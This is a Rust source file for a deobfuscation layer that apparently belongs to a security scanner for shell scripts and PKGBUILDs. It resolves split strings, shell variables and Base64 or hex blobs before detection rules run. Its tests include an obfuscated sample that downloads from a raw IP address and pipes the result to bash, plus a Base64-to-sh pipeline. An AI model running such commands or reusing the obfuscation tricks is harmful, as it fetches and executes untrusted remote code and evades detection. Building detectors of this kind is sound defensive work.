//! Static deobfuscation pre-layer for shell scripts, PKGBUILDs and source code.
//!
//! Produces a "shadow" copy of a script with the same line count so the scan rules can run
//! on the resolved version as well:
//! - joins adjacent quoted string fragments (`"ht""tp://"` -> `"http://"`)
//! - resolves simple literal shell variables (`a=cu; b=rl; ${a}${b} -s` -> `curl -s`)
//! - expands `${VAR:-literal}` default values (`${SHELL:-bash}` -> `bash`)
//! - decodes embedded Base64 / hex blobs and appends the plaintext to that line

use regex::Regex;
use std::collections::HashMap;
use std::sync::OnceLock;

const MAX_VAR_VALUE_LEN: usize = 256;

fn double_quote_join_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r#""([^"\n]*)""([^"\n]*)""#).unwrap())
}

fn single_quote_join_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r#"'([^'\n]*)''([^'\n]*)'"#).unwrap())
}

fn default_value_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r#"\$\{[A-Za-z_][A-Za-z0-9_]*:-([^}${}`"'\\]+)\}"#).unwrap())
}

fn base64_blob_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"[A-Za-z0-9+/]{16,}={0,2}").unwrap())
}

fn hex_blob_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)\b[0-9a-f]{24,}\b").unwrap())
}

/// Joins adjacent quoted fragments: `"ht""tp://x"` -> `"http://x"`, `'ba''sh'` -> `'bash'`,
/// and removes empty quote pairs embedded in a token: `bas""h` -> `bash`.
pub fn join_quoted_fragments(line: &str) -> String {
    let mut current = line.to_string();
    for _ in 0..4 {
        let next = double_quote_join_regex()
            .replace_all(&current, r#""$1$2""#)
            .to_string();
        let next = single_quote_join_regex()
            .replace_all(&next, "'$1$2'")
            .to_string();
        let next = next.replace("\"\"", "").replace("''", "");
        if next == current {
            break;
        }
        current = next;
    }
    current
}

/// Splits a line into `;`-separated statements while respecting quotes.
fn split_statements(line: &str) -> Vec<&str> {
    let mut parts = Vec::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    let mut start = 0usize;
    for (i, c) in line.char_indices() {
        if escaped {
            escaped = false;
            continue;
        }
        match c {
            '\\' if !in_single => escaped = true,
            '\'' if !in_double => in_single = !in_single,
            '"' if !in_single => in_double = !in_double,
            ';' if !in_single && !in_double => {
                parts.push(line[start..i].trim());
                start = i + 1;
            }
            _ => {}
        }
    }
    parts.push(line[start..].trim());
    parts
}

fn is_valid_ident(name: &str) -> bool {
    let mut chars = name.chars();
    match chars.next() {
        Some(c) if c.is_ascii_alphabetic() || c == '_' => {}
        _ => return false,
    }
    chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

fn unquote_literal(raw: &str) -> Option<String> {
    let value = raw.trim();
    if value.is_empty() || value.len() > MAX_VAR_VALUE_LEN {
        return None;
    }
    let inner = if value.len() >= 2
        && ((value.starts_with('"') && value.ends_with('"'))
            || (value.starts_with('\'') && value.ends_with('\'')))
    {
        &value[1..value.len() - 1]
    } else {
        value
    };
    // Only literal values qualify: no expansion, command substitution or shell operators.
    if inner.contains('$')
        || inner.contains('`')
        || inner.contains('(')
        || inner.contains(')')
        || inner.contains(';')
        || inner.contains('|')
        || inner.contains('&')
        || inner.contains('<')
        || inner.contains('>')
        || inner.contains('\n')
    {
        return None;
    }
    // Bare values cannot contain whitespace.
    let was_quoted = inner.len() != value.len();
    if !was_quoted && inner.chars().any(char::is_whitespace) {
        return None;
    }
    Some(inner.to_string())
}

/// Collects simple literal shell variable assignments (`a=cu`, `b="rl"`, `c="ba""sh"`).
pub fn collect_shell_literals(content: &str) -> HashMap<String, String> {
    let mut vars: HashMap<String, String> = HashMap::new();
    for raw_line in content.lines() {
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let line = join_quoted_fragments(trimmed);
        for stmt in split_statements(&line) {
            let mut s = stmt.trim();
            for prefix in [
                "export ",
                "local ",
                "readonly ",
                "declare -x ",
                "declare ",
                "typeset ",
            ] {
                if let Some(rest) = s.strip_prefix(prefix) {
                    s = rest.trim_start();
                    break;
                }
            }
            let Some((lhs, rhs)) = s.split_once('=') else {
                continue;
            };
            let name = lhs.trim();
            if !is_valid_ident(name) {
                continue;
            }
            if let Some(value) = unquote_literal(rhs) {
                vars.insert(name.to_string(), value);
            }
        }
    }
    vars
}

fn substitute_vars(line: &str, vars: &HashMap<String, String>) -> String {
    if vars.is_empty() || !line.contains('$') {
        return line.to_string();
    }
    let bytes = line.as_bytes();
    let mut out = String::with_capacity(line.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'$' {
            // ${NAME}
            if i + 1 < bytes.len() && bytes[i + 1] == b'{' {
                if let Some(close_rel) = line[i + 2..].find('}') {
                    let inner = &line[i + 2..i + 2 + close_rel];
                    if let Some(val) = vars.get(inner) {
                        out.push_str(val);
                        i = i + 2 + close_rel + 1;
                        continue;
                    }
                }
            } else if i + 1 < bytes.len()
                && (bytes[i + 1].is_ascii_alphabetic() || bytes[i + 1] == b'_')
            {
                let mut j = i + 1;
                while j < bytes.len() && (bytes[j].is_ascii_alphanumeric() || bytes[j] == b'_') {
                    j += 1;
                }
                let name = &line[i + 1..j];
                if let Some(val) = vars.get(name) {
                    out.push_str(val);
                    i = j;
                    continue;
                }
            }
        }
        let Some(ch) = line[i..].chars().next() else {
            break;
        };
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

fn expand_vars(line: &str, vars: &HashMap<String, String>) -> String {
    let mut current = line.to_string();
    for _ in 0..4 {
        let with_defaults = default_value_regex()
            .replace_all(&current, |caps: &regex::Captures| caps[1].to_string())
            .to_string();
        let next = substitute_vars(&with_defaults, vars);
        if next == current {
            break;
        }
        current = next;
    }
    current
}

fn base64_decode(input: &str) -> Option<Vec<u8>> {
    let trimmed = input.trim_end_matches('=');
    if trimmed.len() % 4 == 1 {
        return None;
    }
    let mut out = Vec::with_capacity(trimmed.len() * 3 / 4);
    let mut acc: u32 = 0;
    let mut bits: u32 = 0;
    for b in trimmed.bytes() {
        let val = match b {
            b'A'..=b'Z' => b - b'A',
            b'a'..=b'z' => b - b'a' + 26,
            b'0'..=b'9' => b - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            _ => return None,
        } as u32;
        acc = (acc << 6) | val;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push(((acc >> bits) & 0xFF) as u8);
        }
    }
    Some(out)
}

fn printable_text(bytes: &[u8]) -> Option<String> {
    if bytes.len() < 6 {
        return None;
    }
    if !bytes
        .iter()
        .all(|&b| (0x20..=0x7E).contains(&b) || b == b'\n' || b == b'\r' || b == b'\t')
    {
        return None;
    }
    let text = String::from_utf8(bytes.to_vec()).ok()?;
    let collapsed = text
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    let has_command_shape = collapsed.contains(' ')
        || collapsed.contains('/')
        || collapsed.contains('|')
        || collapsed.contains(';')
        || collapsed.contains('$')
        || collapsed.contains('=')
        || collapsed.contains(':');
    if has_command_shape {
        Some(collapsed)
    } else {
        None
    }
}

fn append_decoded_blobs(line: &str) -> String {
    let lower = line.to_ascii_lowercase();
    if lower.contains("sums") || lower.contains("validpgpkeys") {
        return line.to_string();
    }
    let mut additions: Vec<String> = Vec::new();

    for m in base64_blob_regex().find_iter(line).take(6) {
        let candidate = m.as_str();
        if candidate.chars().all(|c| c.is_ascii_digit()) {
            continue;
        }
        let Some(bytes) = base64_decode(candidate) else {
            continue;
        };
        if let Some(decoded) = printable_text(&bytes) {
            if !line.contains(&decoded) && !additions.contains(&decoded) {
                additions.push(decoded);
            }
        }
    }

    // Hex payloads decoded by tools like `xxd -r -p`
    if lower.contains("xxd") {
        for m in hex_blob_regex().find_iter(line).take(3) {
            let hex = m.as_str();
            if hex.len() % 2 != 0 {
                continue;
            }
            let mut bytes = Vec::with_capacity(hex.len() / 2);
            let mut ok = true;
            for pair in hex.as_bytes().chunks(2) {
                let s = std::str::from_utf8(pair).unwrap_or("");
                match u8::from_str_radix(s, 16) {
                    Ok(b) => bytes.push(b),
                    Err(_) => {
                        ok = false;
                        break;
                    }
                }
            }
            if ok {
                if let Some(decoded) = printable_text(&bytes) {
                    if !line.contains(&decoded) && !additions.contains(&decoded) {
                        additions.push(decoded);
                    }
                }
            }
        }
    }

    if additions.is_empty() {
        return line.to_string();
    }
    format!("{line} {}", additions.join(" "))
}

/// Returns a line-aligned "shadow" copy of `content` with common obfuscation resolved.
pub fn deobfuscate_script(content: &str) -> String {
    let vars = collect_shell_literals(content);
    let mut out: Vec<String> = Vec::new();
    for line in content.lines() {
        let joined = join_quoted_fragments(line);
        let expanded = expand_vars(&joined, &vars);
        let decoded = append_decoded_blobs(&expanded);
        out.push(decoded);
    }
    out.join("\n")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn resolves_string_fragments_and_variables() {
        let script = "a=cu; b=rl\n${a}${b} -s \"ht\"\"tp://45.77.12.9/x\" | ${SHELL:-bash}\n";
        let out = deobfuscate_script(script);
        assert!(out.contains("curl -s \"http://45.77.12.9/x\" | bash"), "{out}");
    }

    #[test]
    fn decodes_base64_payloads_into_shadow_line() {
        let script = "echo aGVsbG8gZnJvbSBwYXlsb2Fk | base64 -d | sh\n";
        let out = deobfuscate_script(script);
        assert!(out.contains("hello from payload"), "{out}");
    }
}
